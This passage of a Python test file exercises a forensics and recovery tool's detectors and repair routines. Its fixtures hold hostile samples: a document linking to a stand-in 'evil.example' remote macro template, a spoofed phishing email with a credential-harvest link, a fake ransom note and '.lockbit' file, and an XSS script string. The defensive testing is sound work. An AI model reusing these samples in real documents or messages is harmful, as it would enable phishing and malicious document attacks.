                zf.writestr("word/vbaProject.bin", b"FAKE_MACRO_BIN")
                zf.writestr("word/_rels/document.xml.rels", '<Relationship TargetMode="External" Target="https://evil.example/t.dotm"/>')
            res = ff.f5d.triage_documents(td, out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["documents_scanned"], 2)
            self.assertEqual(res["high_or_critical"], 2)

    def test_email_forensics_spf_dkim_dmarc_and_spoof(self):
        with tempfile.TemporaryDirectory() as td:
            eml = Path(td) / "phish.eml"
            eml.write_text(
                "From: CEO <ceo@corp.example.com>\n"
                "Reply-To: hacker@evil.example.net\n"
                "Return-Path: <bounce@evil.example.net>\n"
                "Subject: Urgent Wire\n"
                "Authentication-Results: mx.example; spf=fail; dkim=none; dmarc=fail\n"
                "Received: from relay1.evil.example by mx.corp.example\n"
                "MIME-Version: 1.0\n"
                "Content-Type: text/plain; charset=utf-8\n\n"
                "Click https://login.evil.example.net/verify\n",
                encoding="utf-8",
            )
            res = ff.f5d.analyze_email_forensics(str(eml), out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["emails_parsed"], 1)
            rec = res["records"][0]
            self.assertTrue(rec["reply_to_mismatch"])
            self.assertEqual(rec["spf"], "fail")
            self.assertEqual(rec["dmarc"], "fail")
            self.assertEqual(rec["relay_hops"], 1)

    def test_ransomware_detector_flags_notes_ext_and_entropy(self):
        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "README_DECRYPT.txt").write_text("Your files are encrypted", encoding="utf-8")
            (Path(td) / "db.sql.lockbit").write_bytes(_os.urandom(1024))
            res = ff.f5d.detect_ransomware_indicators(td, out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["verdict"], "critical")
            self.assertEqual(len(res["ransom_notes"]), 1)
            self.assertEqual(res["suspicious_extensions"].get(".lockbit"), 1)
            self.assertGreaterEqual(len(res["high_entropy_files"]), 1)

    def test_cloud_container_audit_redacts_secrets(self):
        with tempfile.TemporaryDirectory() as td:
            fake_aws = "AKIA" + "1234567890ABCDEF"
            fake_env = Path(td) / ".env"
            fake_env.write_text(f"AWS_ACCESS_KEY_ID={fake_aws}\nDB_PASSWORD=SuperSecretPass9876!\n", encoding="utf-8")
            res = ff.f5c.audit_cloud_and_containers(td, out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["secret_exposures"], 2)
            raw_rep = (Path(td) / "Cloud Container Audit Report.json").read_text(encoding="utf-8")
            self.assertNotIn(fake_aws, raw_rep)
            self.assertNotIn("SuperSecretPass9876!", raw_rep)
            self.assertIn("<REDACTED sha256:", raw_rep)

    def test_unified_case_dashboard_html_and_xss_escape(self):
        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "Ransomware Triage Report.json").write_text(
                json.dumps({"verdict": "<script>alert(1)</script>", "risk_score": 80}), encoding="utf-8"
            )
            d = ff.f5r.build_unified_case_dashboard(td, log_fn=lambda *_: None)
            self.assertEqual(d["reports_loaded"], 1)
            html_out = Path(d["path"]).read_text(encoding="utf-8")
            self.assertNotIn("<script>alert(1)</script>", html_out)
            self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", html_out)

    def test_web_ui_exposes_v5_controls(self):
        for btn in ("sigma", "stix", "seal", "vdisk", "pcap", "usn", "triage", "yara-gen", "wal", "browser-audit", "recycle", "linux-audit", "doc-triage", "email", "ransom", "cloud-audit", "dashboard"):
            self.assertIn(f"start('{btn}')", ff.WEB_HTML)

    def test_safe_startup_defaults_no_wipe_no_cyber_keyword(self):
        import inspect
        sig = inspect.signature(ff.run_full_scan)
        self.assertEqual(sig.parameters["keyword"].default, "")
        tui_src = inspect.getsource(ff.run_kali_tui)
        self.assertNotIn("[10/10]", tui_src)
        self.assertIn("(no/clear/purge/dod3 or 0-3) [no]", tui_src)
        self.assertNotIn('or "Cybersecurity"', tui_src)

    def test_wsl_bridge_omits_wipe_method_when_no(self):
        captured = []
        with patch.object(ff, "IS_WIN", False), \
             patch.object(ff.shutil, "which", return_value="/mnt/c/Windows/System32/powershell.exe"), \
             patch.object(ff.subprocess, "check_output", return_value=r"C:\tmp\ff.py"), \
             patch.object(ff.subprocess, "run", side_effect=lambda c, **kw: captured.append(c)):
            ff._wsl_bridge_if_needed(
                r"\\.\J:", "batch", r"C:\out", 1, 5, False,
                keyword="", wipe_method="no", wipe_passes=1, confirm_wipe="",
                batch_ops="fs,probe,undelete,entropy,carve,turbo,mem,verify,image",
            )
        self.assertEqual(len(captured), 1)
        self.assertNotIn("--wipe-method", captured[0])


# ==============================================================================
# ForensicForge v5.1 Auto-Repair & Original-Name Recovery Suite (Additive)
# ==============================================================================
import io


def _build_ntfs_mft_rec(names, resident_data=None, nonres=None, in_use=False, ads_data=None, usa_seq=0x1234, data_flags=0):
    """Build a valid 1024-byte NTFS $MFT FILE record with USA sector fixup applied."""
    rec = bytearray(1024)
    rec[:4] = b"FILE"
    usa_off = 48
    struct.pack_into("<HH", rec, 4, usa_off, 3)
    struct.pack_into("<H", rec, 20, 56)  # attrs start
    struct.pack_into("<H", rec, 22, 1 if in_use else 0)
    struct.pack_into("<I", rec, 24, 1024)
    struct.pack_into("<I", rec, 28, 1024)
    p = 56

    for ns, nm in names:
        enc = nm.encode("utf-16le")
        body = bytearray(66 + len(enc))
        body[64] = len(nm)
        body[65] = ns
        body[66:] = enc
        al = (24 + len(body) + 7) & ~7
        struct.pack_into("<IIBBHHHI", rec, p, 0x30, al, 0, 0, 0, 0, 0, 0)
        struct.pack_into("<IH", rec, p + 16, len(body), 24)
        rec[p + 24:p + 24 + len(body)] = body
        p += al

    if resident_data is not None:
        al = (24 + len(resident_data) + 7) & ~7
        struct.pack_into("<IIBBHHH", rec, p, 0x80, al, 0, 0, 0, data_flags, 0)
        struct.pack_into("<IH", rec, p + 16, len(resident_data), 24)
        rec[p + 24:p + 24 + len(resident_data)] = resident_data
        p += al

    if nonres is not None:
        real_sz, run_bytes = nonres
        ro = 64
        al = (ro + len(run_bytes) + 7) & ~7
        struct.pack_into("<IIBBHHH", rec, p, 0x80, al, 1, 0, 0, data_flags, 0)
        struct.pack_into("<QQHH", rec, p + 16, 0, max(1, (real_sz + 511) // 512), ro, 0)
        struct.pack_into("<QQQ", rec, p + 40, real_sz, real_sz, real_sz)
        rec[p + ro:p + ro + len(run_bytes)] = run_bytes
        p += al

    if ads_data is not None:
        sname = "Zone.Identifier".encode("utf-16le")
        voff = (24 + len(sname) + 7) & ~7
        al = (voff + len(ads_data) + 7) & ~7
        struct.pack_into("<IIBBHHH", rec, p, 0x80, al, 0, len("Zone.Identifier"), 24, 0, 0)
        struct.pack_into("<IH", rec, p + 16, len(ads_data), voff)
        rec[p + 24:p + 24 + len(sname)] = sname
        rec[p + voff:p + voff + len(ads_data)] = ads_data
        p += al

    struct.pack_into("<I", rec, p, 0xFFFFFFFF)
    # Apply USA sector fixup array
    seq_b = struct.pack("<H", usa_seq)
    rec[usa_off:usa_off + 2] = seq_b
    rec[usa_off + 2:usa_off + 4] = rec[510:512]
    rec[usa_off + 4:usa_off + 6] = rec[1022:1024]
    rec[510:512] = seq_b
    rec[1022:1024] = seq_b
    return bytes(rec)


def _encode_run(lcn_delta, length):
    lb = length.to_bytes(max(1, (length.bit_length() + 7) // 8), "little", signed=False)
    if lcn_delta is None:
        return bytes([len(lb)]) + lb
    # Signed little-endian
    ob_len = 1
    while True:
        try:
            ob = lcn_delta.to_bytes(ob_len, "little", signed=True)
            break
        except OverflowError:
            ob_len += 1
    return bytes([(len(ob) << 4) | len(lb)]) + lb + ob


class V51RepairAndNTFSNameTests(unittest.TestCase):
    def test_all_24_embedded_engines_loaded(self):
        attrs = (
            "fde", "flo", "fec", "feb", "fea", "fad", "fit", "fce", "fmc", "fts",
            "frl", "fsz", "fcp", "fic", "fvf", "fps", "f4c", "f4w", "f4b",
            "f5a", "f5d", "f5c", "f5r", "f5p",
        )
        for a in attrs:
            self.assertIsNotNone(getattr(ff, a), f"Engine {a} failed to load")

    def test_ntfs_fixup_restores_sector_end_bytes(self):
        raw = _build_ntfs_mft_rec([(1, "Report.pdf")], resident_data=b"%PDF-1.7\nhello\n%%EOF\n")
        self.assertEqual(raw[510:512], struct.pack("<H", 0x1234))
        fixed, ok = ff._apply_ntfs_fixup(raw)
        self.assertTrue(ok)
        self.assertEqual(fixed[510:512], b"\x00\x00")

    def test_ntfs_sparse_runlist_preserves_zero_gap(self):
        rl = _encode_run(10, 2) + _encode_run(None, 3) + _encode_run(5, 1) + b"\x00"
        self.assertEqual(ff.parse_ntfs_runlist(rl), [(10, 2), (0, 3), (15, 1)])

    def test_ntfs_mft_parser_prefers_win32_over_dos_and_ignores_ads(self):
        rec = _build_ntfs_mft_rec(
            names=[(1, "PAN Card.jpg"), (2, "PANCAR~1.JPG")],
            resident_data=b"REAL_MAIN_DATA",
            ads_data=b"[ZoneTransfer]\r\nZoneId=3\r\n",
        )
        parsed = ff._parse_ntfs_mft_record(rec)
        self.assertEqual(parsed["name"], "PAN Card.jpg")
        self.assertEqual(parsed["dos_aliases"], ["PANCAR~1.JPG"])
        self.assertEqual(parsed["resident"], b"REAL_MAIN_DATA")

    def test_ntfs_undelete_synthetic_image_resident_and_nonres(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "ntfs.img"
            csz = 4096
            buf = bytearray(32 * csz)
            buf[3:11] = b"NTFS    "
            struct.pack_into("<H", buf, 11, 512)
            struct.pack_into("<b", buf, 13, 8)   # 4096B cluster
            struct.pack_into("<Q", buf, 48, 2)   # $MFT at cluster 2
            struct.pack_into("<b", buf, 64, -10) # 1024B MFT record

            # Rec 0: $MFT itself spanning 1 cluster at LCN 2
            rec0 = _build_ntfs_mft_rec([(1, "$MFT")], nonres=(4096, _encode_run(2, 1) + b"\x00"), in_use=True)
            # Rec 1: Deleted resident JSON file with DOS name listed AFTER Win32 name!
            rec1 = _build_ntfs_mft_rec([(1, "Config File.json"), (2, "CONFIG~1.JSO")], resident_data=b'{"ok": true}')
            # Rec 2: Deleted non-resident valid PDF at LCN 10
            pdf_bytes = _make_synthetic_pdf()
            rec2 = _build_ntfs_mft_rec([(1, "Tax Return.pdf"), (2, "TAXRET~1.PDF")], nonres=(len(pdf_bytes), _encode_run(10, 1) + b"\x00"))
            # Rec 3: Deleted overwritten .docx pointing to Markdown garbage at LCN 11 (must NOT pollute NTFS Undeleted!)
            rec3 = _build_ntfs_mft_rec([(1, "Overwritten.docx")], nonres=(512, _encode_run(11, 1) + b"\x00"))

            mft_off = 2 * csz
            buf[mft_off:mft_off + 1024] = rec0
            buf[mft_off + 1024:mft_off + 2048] = rec1
            buf[mft_off + 2048:mft_off + 3072] = rec2
            buf[mft_off + 3072:mft_off + 4096] = rec3
            buf[10 * csz:10 * csz + len(pdf_bytes)] = pdf_bytes
            buf[11 * csz:11 * csz + 64] = b"# Markdown overwritten cluster data\n" * 1 + b" " * 28
            img.write_bytes(buf)

            out = Path(td) / "out"
            cnt = ff.run_ntfs_undelete(str(img), str(out), log_fn=lambda *_: None)
            self.assertEqual(cnt, 2)
            undel_names = {p.name for p in (out / "NTFS Undeleted").iterdir()}
            self.assertIn("Config File.json", undel_names)
            self.assertIn("Tax Return.pdf", undel_names)
            self.assertNotIn("CONFIG~1.JSO", undel_names)
            self.assertNotIn("Overwritten.docx", undel_names)

    def test_pdf_auto_repair_rebuilds_broken_xref_and_eof(self):
        broken = (
            b"JUNK_PREFIX"
            b"%PDF-1.4\n"
            b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
            b"2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\n"
        )
        res = ff.f5p.repair_file_bytes(broken, ".pdf")
        self.assertEqual(res["status"], "repaired")
        self.assertTrue(res["data"].startswith(b"%PDF-1.4"))
        self.assertIn(b"startxref", res["data"])
        self.assertTrue(res["data"].endswith(b"%%EOF\n"))
        ok, _ = ff.f5p.validate_file_openable(res["data"], ".pdf")
        self.assertTrue(ok)

    def test_zip_docx_auto_repair_rebuilds_missing_cd_and_eocd(self):
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr("word/document.xml", "<w:document>hello</w:document>")
        full_zip = bio.getvalue()
        cd_pos = full_zip.find(b"PK\x01\x02")
        self.assertGreater(cd_pos, 0)
        truncated = b"LEAD_JUNK" + full_zip[:cd_pos]  # Central Directory + EOCD stripped!
        res = ff.f5p.repair_file_bytes(truncated, ".docx")
        self.assertEqual(res["status"], "repaired")
        self.assertEqual(res["new_ext"], ".docx")
        with zipfile.ZipFile(io.BytesIO(res["data"]), "r") as zf:
            self.assertIsNone(zf.testzip())
            self.assertIn("word/document.xml", zf.namelist())

    def test_png_auto_repair_stitches_gap_and_restores_iend(self):
        png_ok = _make_synthetic_png()
        iend_pos = png_ok.find(b"IEND") - 4
        broken = b"NOISE" + _make_synthetic_png(corrupt_gap=b"\xDE\xAD\xBE\xEF" * 16)
        broken = broken[:broken.find(b"IEND") - 4]  # Also strip IEND!
        res = ff.f5p.repair_file_bytes(broken, ".png")
        self.assertEqual(res["status"], "repaired")
        self.assertEqual(res["data"], png_ok)
        ok, _ = ff.f5p.validate_file_openable(res["data"], ".png")
        self.assertTrue(ok)

    def test_jpeg_auto_repair_strips_junk_and_restores_eoi(self):
        jpg_no_eoi = b"GARBAGE" + _make_synthetic_jpeg()[:-2] + b"\x00" * 128
        # Inject extra bytes so scan length >= 64
        app0 = b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
        sof0 = b"\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00"
        sos = b"\xff\xda\x00\x08\x01\x01\x00\x00\x3f\x00"
        body = b"\xff\xd8" + app0 + sof0 + sos + (b"\x12\x34\x56\x78" * 24)
        repaired, acts = ff.f5p.repair_jpeg(b"LEAD" + body)
        self.assertIsNotNone(repaired)
        self.assertTrue(repaired.startswith(b"\xff\xd8"))
        self.assertTrue(repaired.endswith(b"\xff\xd9"))
        self.assertIn("jpeg_restored_missing_eoi", acts)

    def test_gzip_and_sqlite_slack_trim_and_verify(self):
        gz_raw = b"JUNK" + zlib.compress(b"hello world", level=6)
        # Proper gzip header via wbits=31
        co = zlib.compressobj(level=6, wbits=31)
        gz = co.compress(b"forensic gzip payload") + co.flush()
        res_gz = ff.f5p.repair_file_bytes(gz + b"\xAA" * 512, ".gz")
        self.assertEqual(res_gz["status"], "repaired")
        self.assertEqual(res_gz["data"], gz)

        with tempfile.TemporaryDirectory() as td:
            dbp = Path(td) / "t.sqlite"
            con = sqlite3.connect(str(dbp))
            con.execute("CREATE TABLE items (id INT, name TEXT)")
            con.execute("INSERT INTO items VALUES (1, 'alpha')")
            con.commit()
            con.close()
            raw_db = dbp.read_bytes()
            res_db = ff.f5p.repair_file_bytes(raw_db + b"\xFF" * 1024, ".sqlite")
            self.assertEqual(res_db["status"], "repaired")
            self.assertEqual(res_db["data"], raw_db)

    def test_recycle_bin_I_to_R_and_cross_type_salvage(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            orig_path = r"C:\Users\Pratik\Desktop\Important Resume.pdf"
            enc = (orig_path + "\x00").encode("utf-16le")
            i_buf = struct.pack("<QQQI", 2, 1024, 133700000000000000, len(orig_path) + 1) + enc
            (root / "$IABC123.pdf").write_bytes(i_buf)
            (root / "$RABC123.pdf").write_bytes(_make_synthetic_pdf())

            # Put a valid ZIP misnamed as .png (reused cluster simulation)
            zbio = io.BytesIO()
            with zipfile.ZipFile(zbio, "w") as zf:
                zf.writestr("notes.csv", "a,b\n1,2\n")
            (root / "OldPhoto.png").write_bytes(zbio.getvalue())
            # Put an overwritten .docx containing garbage text
            (root / "Broken.docx").write_bytes(b"not a docx at all")

            summary = ff.f5p.auto_repair_and_verify_dir(str(root), log_fn=lambda *_: None, preserve_originals=False)
            self.assertEqual(summary["cross_type_salvaged"], 1)
            self.assertEqual(summary["quarantined_unrecoverable"], 1)
            self.assertTrue((root / "Important Resume.pdf").is_file())
            self.assertTrue((root / "Reused Cluster Salvaged" / "OldPhoto.zip").is_file())
            self.assertTrue((root / "Corrupt Or Partial" / "Broken.docx").is_file())

    def test_fs_inspect_blank_keyword_ntfs_image(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "fs.img"
            csz = 4096
            buf = bytearray(8 * csz)
            buf[3:11] = b"NTFS    "
            struct.pack_into("<H", buf, 11, 512)
            struct.pack_into("<b", buf, 13, 8)
            struct.pack_into("<Q", buf, 48, 2)
            rec = _build_ntfs_mft_rec([(1, "RealDoc.pdf"), (2, "REALDO~1.PDF")], resident_data=b"%PDF-1.7\n%%EOF\n")
            buf[2 * csz:2 * csz + 1024] = rec
            img.write_bytes(buf)
            logs = []
            ff.run_fs_inspect(str(img), "", log_fn=logs.append)
            joined = "\n".join(logs)
            self.assertIn("RealDoc.pdf", joined)
            self.assertNotIn("REALDO~1.PDF", joined)

    def test_web_ui_exposes_repair_mode(self):
        self.assertIn("start('repair')", ff.WEB_HTML)

    def test_strict_ooxml_ext_detection_requires_main_xml(self):
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w") as zf:
            zf.writestr("ppt/theme/theme1.xml", "<theme/>")  # No ppt/presentation.xml!
        with zipfile.ZipFile(io.BytesIO(bio.getvalue()), "r") as zf:
            self.assertEqual(ff.f5p._detect_ooxml_ext(zf), ".zip")

        bio2 = io.BytesIO()
        with zipfile.ZipFile(bio2, "w") as zf:
            zf.writestr("ppt/presentation.xml", "<p:presentation/>")
        with zipfile.ZipFile(io.BytesIO(bio2.getvalue()), "r") as zf:
            self.assertEqual(ff.f5p._detect_ooxml_ext(zf), ".pptx")

    def test_strict_elf_validator_and_tail_trim(self):
        fake = b"\x7fELF" + b"\x00" * 100
        ok, _ = ff.f5p.validate_file_openable(fake, ".elf")
        self.assertFalse(ok)
        # Valid minimal ELF64 LE with 1 section header at offset 64 (total 128B) + 512B trailing junk
        ehdr = bytearray(64)
        ehdr[:4] = b"\x7fELF"
        ehdr[4], ehdr[5], ehdr[6] = 2, 1, 1  # 64-bit, LE, EV_CURRENT
        struct.pack_into("<HH", ehdr, 16, 2, 62)  # ET_EXEC, EM_X86_64
        struct.pack_into("<QQ", ehdr, 32, 0, 64)  # e_phoff=0, e_shoff=64
        struct.pack_into("<HHHH", ehdr, 54, 56, 0, 64, 1)
        shdr = bytearray(64)
        elf = bytes(ehdr + shdr)
        res = ff.f5p.repair_file_bytes(elf + b"\xAA" * 512, ".elf")
        self.assertEqual(res["status"], "repaired")
        self.assertEqual(len(res["data"]), 128)
        ok2, _ = ff.f5p.validate_file_openable(res["data"], ".elf")
        self.assertTrue(ok2)

    def test_ntfs_undelete_skips_noext_hash_blobs(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "noext.img"
            csz = 4096
            buf = bytearray(16 * csz)
            buf[3:11] = b"NTFS    "
            struct.pack_into("<H", buf, 11, 512)
            struct.pack_into("<b", buf, 13, 8)
            struct.pack_into("<Q", buf, 48, 2)
            struct.pack_into("<b", buf, 64, -10)
            rec0 = _build_ntfs_mft_rec([(1, "$MFT")], nonres=(4096, _encode_run(2, 1) + b"\x00"), in_use=True)
            rec_blob = _build_ntfs_mft_rec([(1, "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2")], resident_data=b"raw_git_blob_bytes")
            rec_pdf = _build_ntfs_mft_rec([(1, "KeepMe.pdf")], nonres=(len(_make_synthetic_pdf()), _encode_run(10, 1) + b"\x00"))
            mft_off = 2 * csz
            buf[mft_off:mft_off + 1024] = rec0
            buf[mft_off + 1024:mft_off + 2048] = rec_blob
            buf[mft_off + 2048:mft_off + 3072] = rec_pdf
            pdf = _make_synthetic_pdf()
            buf[10 * csz:10 * csz + len(pdf)] = pdf
            img.write_bytes(buf)
            out = Path(td) / "out"
            cnt = ff.run_ntfs_undelete(str(img), str(out), log_fn=lambda *_: None)
            self.assertEqual(cnt, 1)
            names = {p.name for p in (out / "NTFS Undeleted").iterdir()}
            self.assertEqual(names, {"KeepMe.pdf"})

    def test_save_dedup_repairs_broken_pdf_inline_and_drops_corrupt(self):
        with tempfile.TemporaryDirectory() as td:
            seen = set()
            broken_pdf = (
                b"NOISE%PDF-1.4\n"
                b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
                b"2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\n"
            )
            carve_d = Path(td) / "Carved Files"
            carve_d.mkdir()
            self.assertTrue(ff.save_dedup(str(carve_d / "Carved 100.pdf"), broken_pdf, seen))
            rep_files = list((Path(td) / "Repaired Openable").glob("*.pdf"))
            self.assertEqual(len(rep_files), 1)
            ok, _ = ff.f5p.validate_file_openable(rep_files[0].read_bytes(), ".pdf")
            self.assertTrue(ok)
            # Corrupt PDF must be dropped inline, never written as broken garbage!
            self.assertFalse(ff.save_dedup(str(carve_d / "Carved 200.pdf"), b"NOT_A_PDF_GARBAGE", seen))
            self.assertEqual(list(carve_d.rglob("*.pdf")), [])

    def test_save_dedup_routes_cross_type_inline_with_true_ext(self):
        with tempfile.TemporaryDirectory() as td:
            seen = set()
            zbio = io.BytesIO()
            with zipfile.ZipFile(zbio, "w") as zf:
                zf.writestr("hello.txt", "world")
            carve_d = Path(td) / "Carved Files"
            carve_d.mkdir()
            self.assertTrue(ff.save_dedup(str(carve_d / "SamplePic.png"), zbio.getvalue(), seen))
            salv = list((Path(td) / "Reused Cluster Salvaged").glob("SamplePic.zip"))
            self.assertEqual(len(salv), 1)
            self.assertIn("DIGITAL FORENSICS &amp; RECOVERY v5.1", ff.WEB_HTML)


# ==============================================================================
# ForensicForge v5.1.1 Evidence Integrity & Review-Hardening Suite (Additive)
# ==============================================================================


class V511EvidenceIntegrityTests(unittest.TestCase):
    def test_verify_readonly_preserves_paths_and_hashes(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            f_ok = root / "valid.pdf"
            f_ok.write_bytes(_make_synthetic_pdf())
            f_bad = root / "broken.pdf"
            f_bad.write_bytes(b"NOISE%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\n")
            f_unk = root / "blob.xyzunknown"
            f_unk.write_bytes(b"\x01\x02\x03\x04opaque")
            before = {p.name: hashlib.sha256(p.read_bytes()).hexdigest() for p in (f_ok, f_bad, f_unk)}

            summary = ff.run_verify(str(root), log_fn=lambda *_: None, read_only=True)
            after = {p.name: hashlib.sha256(p.read_bytes()).hexdigest() for p in (f_ok, f_bad, f_unk)}
            self.assertEqual(before, after)
            self.assertFalse((root / "Repaired Openable").exists())
            self.assertFalse((root / "Corrupt Or Partial").exists())
            self.assertEqual(summary["status_breakdown"]["VERIFIED"], 1)
            self.assertEqual(summary["status_breakdown"]["REPAIRED"], 1)
            self.assertEqual(summary["status_breakdown"]["UNVERIFIED"], 1)

    def test_unverified_extension_not_counted_as_verified(self):
        ok, status = ff.f5p.validate_file_openable(b"arbitrary unknown data", ".customext")
        self.assertFalse(ok)
        self.assertEqual(status, "UNVERIFIED")
        res = ff.f5p.repair_file_bytes(b"arbitrary unknown data", ".customext")
        self.assertEqual(res["forensic_status"], "UNVERIFIED")
        self.assertEqual(res["status"], "unverified")

    def test_checkpoint_job_isolation_incomplete_offset_and_source_identity(self):
        with tempfile.TemporaryDirectory() as td:
            st1 = ff.fcp.CheckpointStore(td, "jobA", "a.img", 0, 2, False, source_identity="100:aaaa")
            st1.mark_block_done(0, ["hash_a1", "hash_a2"], files_saved=2)
            st1.mark_block_incomplete(2, 123456, ["hash_a3"], files_saved=3)
            st1.close()

            st2 = ff.fcp.CheckpointStore(td, "jobB", "b.img", 0, 2, False, source_identity="200:bbbb")
            self.assertEqual(st2.load_seen_hashes(), set())  # Isolated from jobA!
            self.assertEqual(st2.summary()["unique_hashes"], 0)
            st2.close()

            # Same jobA resumes with exact incomplete byte offset
            st1r = ff.fcp.CheckpointStore(td, "jobA", "a.img", 0, 2, False, source_identity="100:aaaa")
            self.assertEqual(st1r.load_completed_blocks(), {0})
            self.assertEqual(st1r.load_incomplete_offsets(), {2: 123456})
            self.assertEqual(st1r.load_seen_hashes(), {"hash_a1", "hash_a2", "hash_a3"})
            st1r.close()

            # Different source identity must raise ValueError!
            with self.assertRaises(ValueError):
                ff.fcp.CheckpointStore(td, "jobA", "a.img", 0, 2, False, source_identity="999:wrong")

    def test_dd_imager_readback_verify_and_cancel_status(self):
        with tempfile.TemporaryDirectory() as td:
            src_img = Path(td) / "src.raw"
            src_img.write_bytes(b"FORENSIC_BLOCK_" * 1024)
            out_d = Path(td) / "out"
            dd_p, digest = ff.feb.acquire_forensic_dd_image(str(src_img), str(out_d), max_gb=0, log_fn=lambda *_: None)
            rep = json.loads(Path(dd_p + ".report.json").read_text(encoding="utf-8"))
            self.assertEqual(rep["acquisition_status"], "COMPLETED")
            self.assertEqual(rep["image_readback"], "VERIFIED")
            self.assertEqual(rep["write_stream_sha256"], rep["readback_sha256"])

            # Cancelled imaging must report CANCELLED_PARTIAL (never COMPLETED)
            ev = threading.Event()
            ev.set()
            dd_c, _ = ff.feb.acquire_forensic_dd_image(str(src_img), str(out_d), max_gb=0, log_fn=lambda *_: None, stop_ev=ev)
            repc = json.loads(Path(dd_c + ".report.json").read_text(encoding="utf-8"))
            self.assertEqual(repc["acquisition_status"], "CANCELLED_PARTIAL")
            self.assertEqual(repc["source_completeness"], "PARTIAL")

    def test_manifest_uses_jsonl_source_offset_not_filename_regex(self):
        with tempfile.TemporaryDirectory() as td:
            out = Path(td)
            (out / "Carved 1048576_1.png").write_bytes(_make_synthetic_png())
            (out / "Invoice_2025.pdf").write_bytes(_make_synthetic_pdf())
            ff._record_artifact_metadata(
                str(out), "Carved 1048576_1.png",
                source_image="disk.img", source_offset=1048576,
                recovered_name="Carved 1048576_1.png", recovery_method="raw_carving",
                validation_status="VERIFIED",
            )
            ff.fea.generate_evidence_manifest(str(out), log_fn=lambda *_: None)
            csv_txt = (out / "Forensic_Evidence_Manifest.csv").read_text(encoding="utf-8")
            self.assertIn("Carved 1048576_1.png", csv_txt)
            self.assertIn(",1048576,", csv_txt)
            self.assertIn("Invoice_2025.pdf", csv_txt)
            self.assertIn(",unknown,", csv_txt)  # Must NOT invent offset 2025!

    def test_scope_blocks_host_live_triage_on_image_only(self):
        self.assertEqual(ff._resolve_scope("evidence.dd", "auto"), "image-only")
        self.assertEqual(ff._resolve_scope(r"\\.\J:", "auto"), "volume-only")
        self.assertEqual(ff._resolve_scope("evidence.img", "live-triage"), "live-triage")
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "disk.img"
            img.write_bytes(b"\x00" * 65536)
            out = Path(td) / "out"
            out.mkdir()
            with patch.object(ff.flo, "collect_live_system_triage") as m_live, \
                 patch.object(ff.flo, "extract_windows_vss_browser_reg") as m_vss:
                ff.run_full_scan(
                    str(img), str(out), 0, 1, log_fn=lambda *_: None,
                    opts={"fs": False, "undelete": False, "entropy": False, "carve": False, "ioc": True, "browser": False, "verify": False},
                    scope="image-only",
                )
                m_live.assert_not_called()
                m_vss.assert_not_called()

    def test_repair_dry_run_and_preserve_originals_history(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            bp = root / "Broken.pdf"
            orig_bytes = b"NOISE%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\n"
            bp.write_bytes(orig_bytes)
            orig_sha = hashlib.sha256(orig_bytes).hexdigest()

            dr = ff.f5p.auto_repair_and_verify_dir(str(root), log_fn=lambda *_: None, dry_run=True)
            self.assertEqual(dr["auto_repaired"], 1)
            self.assertFalse((root / "Repaired Openable").exists())
            self.assertFalse((root / "Repair History.json").exists())

            pr = ff.f5p.auto_repair_and_verify_dir(str(root), log_fn=lambda *_: None, read_only=False, preserve_originals=True, workers=4)
            self.assertEqual(pr["auto_repaired"], 1)
            self.assertEqual(hashlib.sha256(bp.read_bytes()).hexdigest(), orig_sha)  # Original preserved!
            self.assertTrue((root / "Repaired Openable" / "Broken.pdf").is_file())
            hist = json.loads((root / "Repair History.json").read_text(encoding="utf-8"))
            self.assertEqual(hist["actions"][0]["original_sha256"], orig_sha)
            self.assertNotEqual(hist["actions"][0]["repaired_sha256"], orig_sha)
            self.assertTrue(hist["actions"][0]["original_preserved"])

    def test_hard_reset_option_only_in_step1_tui(self):
        import inspect
        src = inspect.getsource(ff.run_kali_tui)
        step1_part, step3_part = src.split("STEP 3 :: SELECT MODULES", 1)
        self.assertIn("SECURE ERASE & FORMAT (NIST SP 800-88 Rev. 1)", step1_part)
        self.assertIn("SECURE ERASE & FORMAT · NIST SP 800-88 Rev. 1", step1_part)
        self.assertIn("[ W]", step1_part)
        self.assertIn("CONFIRM_ERASE", step1_part)
        self.assertIn("DoD 5220.22-M", step1_part)
        self.assertNotIn("do_wipe", step3_part)
        self.assertNotIn("sanitize_device_nist800_88", step3_part)
        self.assertNotIn("NIST Wipe", step3_part)

    def test_help_box_and_in_depth_guide_present(self):
        import inspect
        src = inspect.getsource(ff.run_kali_tui)
        self.assertIn("HELP & IN-DEPTH GUIDE (SEPARATE MODE)", src)
        self.assertIn("def _show_help_guide", src)
        for topic in (
            "1. QUICK START & WORKFLOWS",
            "2. OUTPUT FOLDERS & REPORTS EXPLAINED",
            "3. 8-STATUS VERIFICATION TAXONOMY",
            "4. INLINE AUTO-REPAIR & ORIGINAL-NAME RESTORATION",
            "5. ALL 24 EMBEDDED ENGINES & CLI MODES CHEATSHEET",
